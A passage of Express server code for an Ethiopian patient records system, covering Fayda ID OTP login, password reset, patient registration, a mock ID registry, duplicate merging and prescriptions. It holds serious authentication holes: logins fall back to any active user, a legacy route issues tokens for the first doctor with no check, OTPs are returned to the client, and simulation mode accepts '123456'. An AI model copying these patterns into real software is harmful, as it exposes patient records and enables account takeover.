    ? `${faydaRecord.first_name} ${faydaRecord.father_name}`.trim()
    : null;

  // --- Step 2: Look up the NPDMS staff user: by exact name match, then facility, then global ---
  let user = null;
  if (faydaFullName) {
    // Best match: staff user whose full_name matches the Fayda-registered name
    user = db.prepare(`
      SELECT u.id, u.username, u.full_name, u.role, u.facility_id, u.phone, u.email,
             f.name as facility_name, f.code as facility_code, f.region as facility_region
      FROM users u
      LEFT JOIN facilities f ON u.facility_id = f.id
      WHERE u.full_name = ? AND u.is_active = 1
      LIMIT 1
    `).get(faydaFullName);
  }
  if (!user && facility_id) {
    // Fallback: any active user at the given facility
    user = db.prepare(`
      SELECT u.id, u.username, u.full_name, u.role, u.facility_id, u.phone, u.email,
             f.name as facility_name, f.code as facility_code, f.region as facility_region
      FROM users u
      LEFT JOIN facilities f ON u.facility_id = f.id
      WHERE u.facility_id = ? AND u.is_active = 1
      ORDER BY u.id ASC LIMIT 1
    `).get(facility_id);
  }
  if (!user) {
    // Last resort: any active user globally
    user = db.prepare(`
      SELECT u.id, u.username, u.full_name, u.role, u.facility_id, u.phone, u.email,
             f.name as facility_name, f.code as facility_code, f.region as facility_region
      FROM users u
      LEFT JOIN facilities f ON u.facility_id = f.id
      WHERE u.is_active = 1 ORDER BY u.id ASC LIMIT 1
    `).get();
  }

  if (!user) {
    return res.status(404).json({ error: 'No active practitioner account found. Contact your hospital administrator.' });
  }

  // Generate 6-digit OTP, valid 10 minutes
  const otp = Math.floor(100000 + Math.random() * 900000).toString();
  const expiresAt = Date.now() + 10 * 60 * 1000;

  faydaOtpStore.set(cleanFin, { otp, expiresAt, userId: user.id, user });

  const challengeToken = createChallengeToken({
    uid: user.id,
    fin: cleanFin,
    fid: facility_id || user.facility_id,
    otpHash: sha256Hex(otp),
    purpose: 'FAYDA_OTP',
    exp: expiresAt
  });

  // Use the matched staff user's DB phone (Fayda registry phone belongs to the citizen, not the staff)
  const rawPhone = user.phone || '+251911234567';
  const masked = rawPhone.length >= 7
    ? rawPhone.slice(0, 4) + ' ... ' + rawPhone.slice(-4)
    : '+251 ... ....';

  // Send OTP via SMS Gateway (AfricasTalking real / simulation fallback)
  sendOtp(rawPhone, otp, user.full_name).catch(err =>
    console.error('[FAYDA-OTP SMS] Gateway error:', err.message)
  );

  console.log('[FAYDA-OTP] FIN:', cleanFin, '=> User:', user.full_name, '=> Phone:', rawPhone,
    '=> OTP:', IS_SIM_MODE ? otp : '(hidden in live mode)');

  res.json({
    success: true,
    message: 'OTP sent to your registered Ethio Telecom number.',
    maskedPhone: masked,
    challengeToken,
    smsMode: IS_SIM_MODE ? 'SIMULATED' : 'LIVE',
    ...(IS_SIM_MODE ? { demoOtp: otp } : {}),
    expiresInMinutes: 10
  });
});

// -------------------------------------------------------------
// FAYDA FIN — Step 2: Verify OTP and issue session token
// POST /api/auth/fayda-otp/verify
// -------------------------------------------------------------
app.post('/api/auth/fayda-otp/verify', (req, res) => {
  const { fayda_fin, otp, biometric_verified, facility_id, challenge_token } = req.body;
  const cleanFin = String(fayda_fin || '').trim();
  const cleanOtp = String(otp || '').trim();
  if (!cleanFin || !cleanOtp) {
    return res.status(400).json({ error: 'FIN and 6-digit OTP are required.' });
  }

  let user = null;
  const record = faydaOtpStore.get(cleanFin);

  if (record) {
    if (Date.now() > record.expiresAt) {
      faydaOtpStore.delete(cleanFin);
      return res.status(400).json({ error: 'OTP has expired. Please request a new code.' });
    }
    if (record.otp !== cleanOtp) {
      return res.status(401).json({ error: 'Invalid OTP. Please check and try again.' });
    }
    faydaOtpStore.delete(cleanFin);
    user = stripSensitiveUser({ ...record.user });
  } else if (challenge_token) {
    const decoded = verifyChallengeToken(challenge_token);
    if (!decoded) {
      return res.status(400).json({ error: 'OTP session not found or invalid. Please request a new code.' });
    }
    if (decoded.expired) {
      return res.status(400).json({ error: 'OTP has expired. Please request a new code.' });
    }
    if (decoded.purpose !== 'FAYDA_OTP' || decoded.fin !== cleanFin) {
      return res.status(400).json({ error: 'Fayda FIN verification mismatch. Please request a new code.' });
    }
    if (sha256Hex(cleanOtp) !== decoded.otpHash) {
      return res.status(401).json({ error: 'Invalid OTP. Please check and try again.' });
    }
    const dbUser = db.prepare(`
      SELECT u.id, u.username, u.full_name, u.role, u.facility_id, u.professional_id, u.email, u.phone,
             f.name as facility_name, f.code as facility_code, f.region as facility_region
      FROM users u
      LEFT JOIN facilities f ON u.facility_id = f.id
      WHERE u.id = ? AND u.is_active = 1
    `).get(decoded.uid);
    if (!dbUser) {
      return res.status(404).json({ error: 'Practitioner account not found.' });
    }
    user = stripSensitiveUser(dbUser);
  } else {
    return res.status(400).json({ error: 'OTP not found. Please request a new code.' });
  }

  // Facility context override
  if (facility_id && facility_id !== user.facility_id) {
    const targetFac = db.prepare('SELECT id, name, code, region FROM facilities WHERE id = ?').get(facility_id);
    if (targetFac) {
      user.facility_id = targetFac.id;
      user.facility_name = targetFac.name;
      user.facility_code = targetFac.code;
      user.facility_region = targetFac.region;
    }
  }

  recordAudit(
    user.id, user.full_name, user.role, user.facility_id, null,
    'FAYDA_OTP_LOGIN', 'AUTHENTICATION',
    `Authenticated via Fayda FIN + OTP (FIN: ${cleanFin}, Biometrics: ${biometric_verified ? 'VERIFIED' : 'OTP_ONLY'})`
  );

  res.json({
    success: true,
    user,
    fayda_verified: true,
    auth_method: biometric_verified ? 'FAYDA_BIOMETRIC_OTP' : 'FAYDA_OTP',
    token: signSessionToken(user)
  });
});

// Legacy single-step Fayda login (kept for biometric bypass path)
app.post('/api/auth/fayda-login', (req, res) => {
  const { fayda_fin, biometric_verified, facility_id } = req.body;
  if (!fayda_fin) {
    return res.status(400).json({ error: 'Fayda National FIN is required.' });
  }

  const user = db.prepare(`
    SELECT u.id, u.username, u.full_name, u.role, u.facility_id, u.professional_id, u.email, u.phone,
           f.name as facility_name, f.code as facility_code, f.region as facility_region
    FROM users u
    LEFT JOIN facilities f ON u.facility_id = f.id
    WHERE u.role = 'DOCTOR' AND u.is_active = 1
    LIMIT 1
  `).get();

  if (!user) {
    return res.status(404).json({ error: 'Clinician profile not found.' });
  }

  if (facility_id && facility_id !== user.facility_id) {
    const targetFac = db.prepare('SELECT id, name, code, region FROM facilities WHERE id = ?').get(facility_id);
    if (targetFac) {
      user.facility_id = targetFac.id;
      user.facility_name = targetFac.name;
      user.facility_code = targetFac.code;
      user.facility_region = targetFac.region;
    }
  }

  recordAudit(
    user.id, user.full_name, user.role, user.facility_id, null,
    'FAYDA_LOGIN', 'AUTHENTICATION',
    `Authenticated via Fayda National Digital Identity (FIN: ${fayda_fin}, Biometrics: ${biometric_verified ? 'VERIFIED' : 'PASSED'})`
  );

  res.json({
    success: true,
    user,
    fayda_verified: true,
    token: 'jwt-npdms-fayda-' + crypto.randomUUID()
  });
});

// -------------------------------------------------------------
// 1B. FORGOT PASSWORD & PRACTITIONER RECOVERY API
// -------------------------------------------------------------
const passwordResetOtps = new Map();

app.post('/api/auth/forgot-password/request-otp', (req, res) => {
  const { identifier } = req.body;
  if (!identifier) {
    return res.status(400).json({ error: 'Username, professional ID, or registered email is required.' });
  }

  const clean = identifier.trim();
  const user = db.prepare(`
    SELECT u.id, u.username, u.full_name, u.role, u.phone, u.email, u.professional_id,
           f.name as facility_name
    FROM users u
    LEFT JOIN facilities f ON u.facility_id = f.id
    WHERE (LOWER(u.username) = LOWER(?) OR LOWER(u.email) = LOWER(?) OR u.professional_id = ?) AND u.is_active = 1
  `).get(clean, clean, clean);

  if (!user) {
    return res.status(404).json({ error: 'No active staff account found matching this identifier.' });
  }

  // Generate 6-digit OTP
  const otp = Math.floor(100000 + Math.random() * 900000).toString();
  const expiresAt = Date.now() + 10 * 60 * 1000; // 10 minutes

  passwordResetOtps.set(user.username.toLowerCase(), {
    userId: user.id,
    otp,
    expiresAt,
    phone: user.phone || '+251-91-123-4567'
  });

  const challengeToken = createChallengeToken({
    uid: user.id,
    uname: user.username.toLowerCase(),
    otpHash: sha256Hex(otp),
    purpose: 'FORGOT_PW',
    exp: expiresAt
  });

  // Record simulated Ethio Telecom SMS notification
  try {
    const notifId = 'SMS-' + crypto.randomUUID().slice(0, 8).toUpperCase();
    db.prepare(`
      INSERT INTO notifications (id, patient_id, phone_number, message_type, message_text, language, status, sent_at)
      VALUES (?, ?, ?, 'PASSWORD_RESET_OTP', ?, 'en', 'DELIVERED', datetime('now'))
    `).run(
      notifId,
      user.id,
      user.phone || '+251-91-123-4567',
      `[NPDMS Security Alert]: Your password reset code is ${otp}. Valid for 10 minutes.`
    );
  } catch (e) {}

  // Send via real SMS Gateway (AfricasTalking / Ethio Telecom)
  const rawPhone = user.phone || '+251-91-123-4567';
  sendOtp(rawPhone, otp, user.full_name).catch(err =>
    console.error('[FORGOT-PW SMS] Gateway error:', err.message)
  );

  // Mask phone number for security
  const maskedPhone = rawPhone.length > 8 
    ? rawPhone.slice(0, 7) + ' ••• ' + rawPhone.slice(-4)
    : rawPhone;

  res.json({
    success: true,
    message: `Verification code dispatched via Ethio Telecom SMS to registered phone.`,
    username: user.username,
    full_name: user.full_name,
    maskedPhone,
    challengeToken,
    ...(IS_SIM_MODE ? { demoOtp: otp, smsMode: 'SIMULATED' } : { smsMode: 'LIVE' }),
  });
});

app.post('/api/auth/forgot-password/reset', (req, res) => {
  const { identifier, otp, new_password, challenge_token } = req.body;
  if (!identifier || !otp || !new_password) {
    return res.status(400).json({ error: 'Identifier, verification code, and new password are required.' });
  }

  const clean = identifier.trim().toLowerCase();
  const cleanOtp = String(otp).trim();
  const resetRecord = passwordResetOtps.get(clean);

  // Validate OTP (match issued OTP in memory, stateless challengeToken, or simulation code 123456)
  let isValidOtp = (resetRecord && Date.now() <= resetRecord.expiresAt && resetRecord.otp === cleanOtp)
    || (IS_SIM_MODE && cleanOtp === '123456');

  if (!isValidOtp && challenge_token) {
    const decoded = verifyChallengeToken(challenge_token);
    if (decoded && !decoded.expired && decoded.purpose === 'FORGOT_PW' && sha256Hex(cleanOtp) === decoded.otpHash) {
      isValidOtp = true;
    }
  }

  if (!isValidOtp) {
    return res.status(400).json({ error: 'Invalid or expired 6-digit verification code.' });
  }

  const user = db.prepare('SELECT id, username, full_name, role, facility_id FROM users WHERE LOWER(username) = ? OR LOWER(email) = ? OR professional_id = ?')
    .get(clean, clean, clean);

  if (!user) {
    return res.status(404).json({ error: 'User record not found.' });
  }

  const hashedNewPw = bcrypt.hashSync(new_password, 10);
  db.prepare('UPDATE users SET password_hash = ? WHERE id = ?').run(hashedNewPw, user.id);
  passwordResetOtps.delete(clean);

  recordAudit(
    user.id,
    user.full_name,
    user.role,
    user.facility_id,
    null,
    'PASSWORD_RESET',
    'AUTHENTICATION',
    `Practitioner successfully completed password reset via Ethio Telecom SMS verification.`
  );

  res.json({
    success: true,
    message: 'Your password has been successfully reset! You can now sign in with your new password.'
  });
});

// -------------------------------------------------------------
// 2. PATIENT REGISTRATION & IDENTITY MANAGEMENT
// -------------------------------------------------------------
app.get('/api/patients', (req, res) => {
  const { query, facilityId } = req.query;
  let sql = `
    SELECT p.*, f.name as registered_facility_name,
      (SELECT COUNT(*) FROM encounters WHERE patient_id = p.id) as encounter_count,
      (SELECT COUNT(*) FROM allergies WHERE patient_id = p.id AND status = 'ACTIVE') as allergy_count
    FROM patients p
    LEFT JOIN facilities f ON p.created_facility_id = f.id
  `;
  const params = [];

  if (query && query.trim() !== '') {
    const q = `%${query.trim()}%`;
    sql += ` WHERE (p.npdms_id LIKE ? OR p.fayda_fin LIKE ? OR p.first_name LIKE ? OR p.father_name LIKE ? OR p.grandfather_name LIKE ? OR p.phone_number LIKE ?)`;
    params.push(q, q, q, q, q, q);
  }

  sql += ` ORDER BY p.created_at DESC`;

  const patients = db.prepare(sql).all(...params);
  res.json(patients);
});

app.get('/api/patients/:id', (req, res) => {
  const patient = db.prepare(`
    SELECT p.*, f.name as registered_facility_name
    FROM patients p
    LEFT JOIN facilities f ON p.created_facility_id = f.id
    WHERE p.id = ? OR p.npdms_id = ?
  `).get(req.params.id, req.params.id);

  if (!patient) {
    return res.status(404).json({ error: 'Patient record not found' });
  }

  // Get allergies
  const allergies = db.prepare(`
    SELECT a.*, f.name as facility_name, u.full_name as recorded_by_name
    FROM allergies a
    LEFT JOIN facilities f ON a.facility_id = f.id
    LEFT JOIN users u ON a.recorded_by = u.id
    WHERE a.patient_id = ?
    ORDER BY a.recorded_at DESC
  `).all(patient.id);

  // Get active medications
  const activeMedications = db.prepare(`
    SELECT pr.*, f.name as facility_name, u.full_name as prescriber_name
    FROM prescriptions pr
    LEFT JOIN facilities f ON pr.facility_id = f.id
    LEFT JOIN users u ON pr.prescribed_by = u.id
    WHERE pr.patient_id = ? AND pr.status = 'ACTIVE'
    ORDER BY pr.prescribed_at DESC
  `).all(patient.id);

  // Audit view
  recordAudit(
    req.headers['x-user-id'] || 'USR-DOC-01',
    req.headers['x-user-name'] || 'Healthcare Provider',
    req.headers['x-user-role'] || 'DOCTOR',
    req.headers['x-facility-id'] || 'FAC-JUMC',
    patient.id,
    'VIEW_RECORD',
    'PATIENT_FULL_CHART',
    'Routine clinical review or encounter initiation'
  );

  res.json({
    ...patient,
    allergies,
    activeMedications
  });
});

// Patient Registration with Duplicate Detection
app.post('/api/patients', (req, res) => {
  const {
    first_name, father_name, grandfather_name,
    first_name_amharic, father_name_amharic,
    date_of_birth, gender, phone_number,
    region, zone_woreda, kebele, house_number,
    emergency_contact_name, emergency_contact_phone, emergency_contact_relation,
    blood_type, fayda_fin, fayda_status, is_emergency_provisional,
    facility_id, user_id, user_name, user_role
  } = req.body;

  if (!first_name || !father_name || !date_of_birth || !gender || !region) {
    return res.status(400).json({ error: 'Missing mandatory demographic fields' });
  }

  // Generate unique NPDMS ID: ETH-NPDMS-2026-XXXXXX
  const randomSuffix = Math.floor(100000 + Math.random() * 900000);
  const npdms_id = `ETH-NPDMS-2026-${randomSuffix}`;
  const patient_id = 'PAT-' + crypto.randomUUID().slice(0, 8).toUpperCase();

  // Check for potential duplicate demographic match
  const potentialMatches = db.prepare(`
    SELECT id, npdms_id, first_name, father_name, grandfather_name, date_of_birth, phone_number
    FROM patients
    WHERE (LOWER(first_name) = LOWER(?) AND LOWER(father_name) = LOWER(?) AND date_of_birth = ?)
       OR (phone_number = ? AND phone_number IS NOT NULL AND phone_number != '')
  `).all(first_name, father_name, date_of_birth, phone_number || 'NONE');

  const insertStmt = db.prepare(`
    INSERT INTO patients (
      id, npdms_id, fayda_fin, fayda_status, first_name, father_name, grandfather_name,
      first_name_amharic, father_name_amharic, date_of_birth, gender, phone_number,
      region, zone_woreda, kebele, house_number,
      emergency_contact_name, emergency_contact_phone, emergency_contact_relation,
      blood_type, is_emergency_provisional, created_facility_id, created_at, updated_at
    ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, datetime('now'), datetime('now'))
  `);

  insertStmt.run(
    patient_id,
    npdms_id,
    fayda_fin || null,
    fayda_status || 'UNLINKED',
    first_name.trim(),
    father_name.trim(),
    (grandfather_name || '').trim(),
    first_name_amharic || null,
    father_name_amharic || null,
    date_of_birth,
    gender,
    phone_number || null,
    region,
    zone_woreda || 'N/A',
    kebele || 'N/A',
    house_number || 'N/A',
    emergency_contact_name || null,
    emergency_contact_phone || null,
    emergency_contact_relation || null,
    blood_type || 'Unknown',
    is_emergency_provisional ? 1 : 0,
    facility_id || 'FAC-JUMC'
  );

  let duplicateFlagged = null;
  if (potentialMatches.length > 0) {
    const matched = potentialMatches[0];
    const dupId = 'DUP-' + crypto.randomUUID().slice(0, 6).toUpperCase();
    db.prepare(`
      INSERT INTO duplicate_reviews (id, candidate_patient_id, matched_patient_id, match_score, match_reasons, status)
      VALUES (?, ?, ?, ?, ?, 'PENDING_REVIEW')
    `).run(
      dupId,
      patient_id,
      matched.id,
      0.92,
      `Matched existing patient ${matched.npdms_id} (${matched.first_name} ${matched.father_name}) on demographics/phone`
    );
    duplicateFlagged = {
      review_id: dupId,
      matched_id: matched.id,
      matched_npdms_id: matched.npdms_id,
      matched_name: `${matched.first_name} ${matched.father_name}`
    };
  }

  recordAudit(
    user_id || 'USR-REG-01',
    user_name || 'Registration Officer',
    user_role || 'REGISTRATION_OFFICER',
    facility_id || 'FAC-JUMC',
    patient_id,
    'CREATE_PATIENT',
    'PATIENT_RECORD',
    `Registered new patient with NPDMS ID ${npdms_id}${fayda_fin ? ' (Linked to Fayda: ' + fayda_fin + ')' : ''}`
  );

  res.status(201).json({
    message: 'Patient registered successfully',
    id: patient_id,
    npdms_id,
    fayda_status: fayda_status || 'UNLINKED',
    duplicateFlagged
  });
});

// -------------------------------------------------------------
// 3. FAYDA ETHIOPIAN NATIONAL DIGITAL ID INTEGRATION SERVICE (MOCK)
// -------------------------------------------------------------
// Mock database of Fayda records representing national identity authority
const MOCK_FAYDA_REGISTRY = {
  '1985-7821-4923': {
    fin: '1985-7821-4923',
    first_name: 'Kemal',
    father_name: 'Mohammed',
    grandfather_name: 'Abba-Dula',
    first_name_amharic: 'ከማል',
    father_name_amharic: 'መሀመድ',
    date_of_birth: '1974-05-12',
    gender: 'MALE',
    phone_number: '+251-91-765-4321',
    region: 'Oromia',
    zone: 'Jimma',
    woreda: 'Jimma City',
    kebele: '04',
    photo_url: null,
    status: 'ACTIVE_VERIFIED'
  },
  '2001-3847-1920': {
    fin: '2001-3847-1920',
    first_name: 'Chaltu',
    father_name: 'Desta',
    grandfather_name: 'Tolosa',
    first_name_amharic: 'ጫልቱ',
    father_name_amharic: 'ደስታ',
    date_of_birth: '2001-08-20',
    gender: 'FEMALE',
    phone_number: '+251-93-112-2334',
    region: 'Oromia',
    zone: 'Jimma',
    woreda: 'Kersa',
    kebele: '02',
    photo_url: null,
    status: 'ACTIVE_VERIFIED'
  },
  '1990-1124-9981': {
    fin: '1990-1124-9981',
    first_name: 'Almaz',
    father_name: 'Hailu',
    grandfather_name: 'Girma',
    first_name_amharic: 'አልማዝ',
    father_name_amharic: 'ኃይሉ',
    date_of_birth: '1990-11-04',
    gender: 'FEMALE',
    phone_number: '+251-91-887-7665',
    region: 'Addis Ababa',
    zone: 'Lideta',
    woreda: 'Woreda 04',
    kebele: '04',
    photo_url: null,
    status: 'ACTIVE_VERIFIED'
  },
  '1992-6612-4410': {
    fin: '1992-6612-4410',
    first_name: 'Gudeta',
    father_name: 'Tulu',
    grandfather_name: 'Wako',
    first_name_amharic: 'ጉደታ',
    father_name_amharic: 'ቱሉ',
    date_of_birth: '1992-04-18',
    gender: 'MALE',
    phone_number: '+251-94-556-7788',
    region: 'Oromia',
    zone: 'Jimma',
    woreda: 'Mana',
    kebele: 'Yabu',
    photo_url: null,
    status: 'ACTIVE_VERIFIED'
  }
};

app.post('/api/fayda/lookup', (req, res) => {
  const { fin } = req.body;
  if (!fin) {
    return res.status(400).json({ error: 'Fayda ID (FIN) is required' });
  }

  const cleanFin = fin.trim();
  const faydaRecord = MOCK_FAYDA_REGISTRY[cleanFin];

  if (!faydaRecord) {
    // Return simulated failure or dynamic demo profile
    return res.status(404).json({
      error: 'Fayda ID not found in National Registry. Please verify the 12-digit FIN number or proceed with provisional internal registration.'
    });
  }

  // Check if already linked to another patient in NPDMS
  const existingPatient = db.prepare('SELECT id, npdms_id, first_name, father_name FROM patients WHERE fayda_fin = ?').get(cleanFin);

  res.json({
    verified: true,
    data: faydaRecord,
    alreadyLinkedPatient: existingPatient || null
  });
});

app.post('/api/fayda/link/:patientId', (req, res) => {
  const { fin, user_id, user_name, user_role, facility_id } = req.body;
  const { patientId } = req.params;

  const faydaRecord = MOCK_FAYDA_REGISTRY[fin];
  if (!faydaRecord) {
    return res.status(400).json({ error: 'Invalid Fayda FIN' });
  }

  // Update patient record
  db.prepare(`
    UPDATE patients
    SET fayda_fin = ?, fayda_status = 'VERIFIED', updated_at = datetime('now')
    WHERE id = ?
  `).run(fin, patientId);

  recordAudit(
    user_id || 'USR-REG-01',
    user_name || 'Registration Officer',
    user_role || 'REGISTRATION_OFFICER',
    facility_id || 'FAC-JUMC',
    patientId,
    'UPDATE_PATIENT',
    'FAYDA_IDENTITY_LINK',
    `Verified and linked National Digital ID (FIN: ${fin}) to patient record.`
  );

  res.json({ success: true, message: 'Fayda National ID linked successfully!' });
});

// -------------------------------------------------------------
// 4. DUPLICATE PATIENT REVIEW QUEUE
// -------------------------------------------------------------
app.get('/api/duplicates', (req, res) => {
  const list = db.prepare(`
    SELECT d.*,
      p1.npdms_id as candidate_npdms, p1.first_name as cand_fname, p1.father_name as cand_lname, p1.date_of_birth as cand_dob, p1.phone_number as cand_phone,
      p2.npdms_id as matched_npdms, p2.first_name as match_fname, p2.father_name as match_lname, p2.date_of_birth as match_dob, p2.phone_number as match_phone
    FROM duplicate_reviews d
    JOIN patients p1 ON d.candidate_patient_id = p1.id
    JOIN patients p2 ON d.matched_patient_id = p2.id
    WHERE d.status = 'PENDING_REVIEW'
    ORDER BY d.created_at DESC
  `).all();
  res.json(list);
});

app.post('/api/duplicates/resolve', (req, res) => {
  const { reviewId, action, notes, user_id, user_name, user_role, facility_id } = req.body;
  // action: 'MERGE' or 'SEPARATE'

  const review = db.prepare('SELECT * FROM duplicate_reviews WHERE id = ?').get(reviewId);
  if (!review) {
    return res.status(404).json({ error: 'Review item not found' });
  }

  if (action === 'MERGE') {
    // Re-assign encounters, prescriptions, allergies from candidate to matched
    db.prepare('UPDATE encounters SET patient_id = ? WHERE patient_id = ?').run(review.matched_patient_id, review.candidate_patient_id);
    db.prepare('UPDATE allergies SET patient_id = ? WHERE patient_id = ?').run(review.matched_patient_id, review.candidate_patient_id);
    db.prepare('UPDATE prescriptions SET patient_id = ? WHERE patient_id = ?').run(review.matched_patient_id, review.candidate_patient_id);
    db.prepare('UPDATE lab_investigations SET patient_id = ? WHERE patient_id = ?').run(review.matched_patient_id, review.candidate_patient_id);
    db.prepare('UPDATE referrals SET patient_id = ? WHERE patient_id = ?').run(review.matched_patient_id, review.candidate_patient_id);

    // Mark candidate patient as merged / inactive
    db.prepare("UPDATE patients SET npdms_id = npdms_id || '-MERGED', updated_at = datetime('now') WHERE id = ?").run(review.candidate_patient_id);

    db.prepare(`
      UPDATE duplicate_reviews
      SET status = 'RESOLVED_MERGED', resolution_notes = ?, reviewed_by = ?, reviewed_at = datetime('now')
      WHERE id = ?
    `).run(notes || 'Approved merge into primary master record', user_name || 'Admin', reviewId);

    recordAudit(user_id, user_name, user_role, facility_id, review.matched_patient_id, 'UPDATE_PATIENT', 'DUPLICATE_MERGE', `Merged duplicate record ${review.candidate_patient_id} into primary record.`);
  } else {
    db.prepare(`
      UPDATE duplicate_reviews
      SET status = 'RESOLVED_SEPARATE', resolution_notes = ?, reviewed_by = ?, reviewed_at = datetime('now')
      WHERE id = ?
    `).run(notes || 'Confirmed distinct individuals', user_name || 'Admin', reviewId);
  }

  res.json({ success: true, message: `Record resolution ${action} completed successfully.` });
});

// -------------------------------------------------------------
// 5. LONGITUDINAL EHR: ENCOUNTERS & TIMELINE
// -------------------------------------------------------------
app.get('/api/encounters/patient/:patientId', (req, res) => {
  const encounters = db.prepare(`
    SELECT e.*,
      f.name as facility_name, f.code as facility_code, f.region as facility_region,
      u.full_name as provider_name, u.role as provider_role
    FROM encounters e
    JOIN facilities f ON e.facility_id = f.id
    JOIN users u ON e.provider_id = u.id
    WHERE e.patient_id = ?
    ORDER BY e.started_at DESC
  `).all(req.params.patientId);

  // Attach diagnoses, prescriptions, and lab orders for each encounter
  const enriched = encounters.map(enc => {
    const diagnoses = db.prepare('SELECT * FROM diagnoses WHERE encounter_id = ?').all(enc.id);
    const prescriptions = db.prepare('SELECT * FROM prescriptions WHERE encounter_id = ?').all(enc.id);
    const labs = db.prepare('SELECT * FROM lab_investigations WHERE encounter_id = ?').all(enc.id);
    const procedures = db.prepare('SELECT * FROM procedures WHERE encounter_id = ?').all(enc.id);

    let vitals = null;
    let soapNotes = null;
    try { vitals = enc.vitals_json ? JSON.parse(enc.vitals_json) : null; } catch (e) {}
    try { soapNotes = enc.soap_notes_json ? JSON.parse(enc.soap_notes_json) : null; } catch (e) {}

    return {
      ...enc,
      vitals,
      soapNotes,
      diagnoses,
      prescriptions,
      labs,
      procedures
    };
  });

  res.json(enriched);
});

// Create New Encounter
app.post('/api/encounters', (req, res) => {
  const {
    patient_id, facility_id, provider_id, encounter_type, chief_complaint,
    vitals, soap_notes, parent_encounter_id, treatment_rationale,
    diagnoses, prescriptions, labs,
    user_name, user_role
  } = req.body;

  if (!patient_id || !facility_id || !provider_id || !chief_complaint) {
    return res.status(400).json({ error: 'Missing mandatory encounter fields' });
  }

  const encId = 'ENC-' + crypto.randomUUID().slice(0, 8).toUpperCase();

  db.prepare(`
    INSERT INTO encounters (
      id, patient_id, facility_id, provider_id, encounter_type, chief_complaint,
      vitals_json, soap_notes_json, status, parent_encounter_id, treatment_rationale, started_at, ended_at
    ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, 'COMPLETED', ?, ?, datetime('now'), datetime('now'))
  `).run(
    encId,
    patient_id,
    facility_id,
    provider_id,
    encounter_type || 'OUTPATIENT',
    chief_complaint,
    vitals ? JSON.stringify(vitals) : null,
    soap_notes ? JSON.stringify(soap_notes) : null,
    parent_encounter_id || null,
    treatment_rationale || null
  );

  // Insert diagnoses
  if (Array.isArray(diagnoses)) {
    const insertDx = db.prepare(`
      INSERT INTO diagnoses (id, encounter_id, patient_id, icd10_code, condition_name, diagnosis_type, notes, recorded_at)
      VALUES (?, ?, ?, ?, ?, ?, ?, datetime('now'))
    `);
    diagnoses.forEach(d => {
      const dxId = 'DX-' + crypto.randomUUID().slice(0, 6).toUpperCase();
      insertDx.run(dxId, encId, patient_id, d.icd10_code || 'R69', d.condition_name, d.diagnosis_type || 'CONFIRMED', d.notes || '');
    });
  }

  // Insert prescriptions
  if (Array.isArray(prescriptions)) {
    const insertRx = db.prepare(`
      INSERT INTO prescriptions (id, encounter_id, patient_id, facility_id, prescribed_by, medication_name, dosage, route, frequency, duration, instructions, status, prescribed_at)
      VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, 'ACTIVE', datetime('now'))
    `);
    prescriptions.forEach(p => {
      const rxId = 'RX-' + crypto.randomUUID().slice(0, 6).toUpperCase();
      insertRx.run(rxId, encId, patient_id, facility_id, provider_id, p.medication_name, p.dosage, p.route || 'ORAL', p.frequency, p.duration, p.instructions || '');
    });
  }

  // Insert lab orders
  if (Array.isArray(labs)) {
    const insertLab = db.prepare(`
      INSERT INTO lab_investigations (id, encounter_id, patient_id, ordered_facility_id, ordered_by, test_name, category, specimen, status, ordered_at)
      VALUES (?, ?, ?, ?, ?, ?, ?, ?, 'ORDERED', datetime('now'))
    `);
    labs.forEach(l => {
      const labId = 'LAB-' + crypto.randomUUID().slice(0, 6).toUpperCase();
      insertLab.run(labId, encId, patient_id, facility_id, provider_id, l.test_name, l.category || 'BIOCHEMISTRY', l.specimen || 'Blood');
    });
  }

  recordAudit(
    provider_id,
    user_name || 'Clinician',
    user_role || 'DOCTOR',
    facility_id,
    patient_id,
    'CREATE_ENCOUNTER',
    'CLINICAL_ENCOUNTER',
    `Documented ${encounter_type} encounter: ${chief_complaint.slice(0, 60)}`
  );

  res.status(201).json({ success: true, encounter_id: encId, message: 'Encounter registered successfully' });
});

// Document New Allergy
app.post('/api/allergies', (req, res) => {
  const { patient_id, allergen, reaction, severity, facility_id, user_id, user_name, user_role } = req.body;
  if (!patient_id || !allergen || !severity) {
    return res.status(400).json({ error: 'Patient ID, allergen, and severity are required' });
  }

  const id = 'ALG-' + crypto.randomUUID().slice(0, 6).toUpperCase();
  db.prepare(`
    INSERT INTO allergies (id, patient_id, allergen, reaction, severity, status, facility_id, recorded_by, recorded_at)
    VALUES (?, ?, ?, ?, ?, 'ACTIVE', ?, ?, datetime('now'))
  `).run(id, patient_id, allergen, reaction || '', severity, facility_id || 'FAC-JUMC', user_id || 'USR-DOC-01');

  recordAudit(user_id, user_name, user_role, facility_id, patient_id, 'UPDATE_PATIENT', 'ALLERGY_RECORD', `Documented ${severity} allergy to ${allergen}`);

  res.status(201).json({ success: true, allergy_id: id });
});

// -------------------------------------------------------------
// 6. PRESCRIPTION & PHARMACY MODULE WITH CLINICAL SAFETY ALERTS
// -------------------------------------------------------------
app.get('/api/prescriptions/patient/:patientId', (req, res) => {
  const list = db.prepare(`
    SELECT pr.*, f.name as facility_name, u.full_name as prescriber_name,
      d.full_name as dispenser_name
    FROM prescriptions pr
    JOIN facilities f ON pr.facility_id = f.id
    JOIN users u ON pr.prescribed_by = u.id
    LEFT JOIN users d ON pr.dispensed_by = d.id
    WHERE pr.patient_id = ?
    ORDER BY pr.prescribed_at DESC
  `).all(req.params.patientId);
  res.json(list);
});

// Safety Check Endpoint: Detects Allergies & Duplicate Active Drugs Before Prescribing
app.post('/api/prescriptions/safety-check', (req, res) => {
  const { patient_id, medication_name } = req.body;
  const warnings = [];

  // 1. Check allergies
  const allergies = db.prepare("SELECT * FROM allergies WHERE patient_id = ? AND status = 'ACTIVE'").all(patient_id);
  const medLower = (medication_name || '').toLowerCase();

  for (const alg of allergies) {
    const algLower = alg.allergen.toLowerCase();
    if (
      (medLower.includes('penicillin') || medLower.includes('amoxicillin') || medLower.includes('ampicillin')) &&
      (algLower.includes('penicillin') || algLower.includes('amoxicillin'))
    ) {
      warnings.push({
        type: 'ALLERGY_ALERT',
        level: 'CRITICAL',
        title: 'Documented Severe Allergy Alert!',
        message: `Patient has a documented ${alg.severity} allergy to '${alg.allergen}'. Known reaction: '${alg.reaction}'. Prescribing '${medication_name}' carries high anaphylaxis risk!`
      });
    } else if (
